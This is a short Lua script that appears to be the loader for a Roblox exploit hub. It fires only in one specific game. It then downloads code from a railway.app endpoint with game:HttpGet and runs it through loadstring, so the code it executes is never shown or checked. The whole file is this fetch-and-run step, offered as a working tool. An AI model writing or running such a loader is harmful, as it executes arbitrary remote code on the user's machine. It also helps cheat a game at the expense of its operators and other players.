if game.PlaceId ~= 7797557521 then
    return
end

local ENDPOINT = "https://ys-hub-protection-gateway-production.up.railway.app/v1/script"

local ok, source = pcall(function()
    return game:HttpGet(ENDPOINT .. "?placeId=" .. tostring(game.PlaceId))
end)

if not ok or type(source) ~= "string" or source == "" then
    return
end

local compile = loadstring(source)
if type(compile) ~= "function" then
    return
end

pcall(compile)
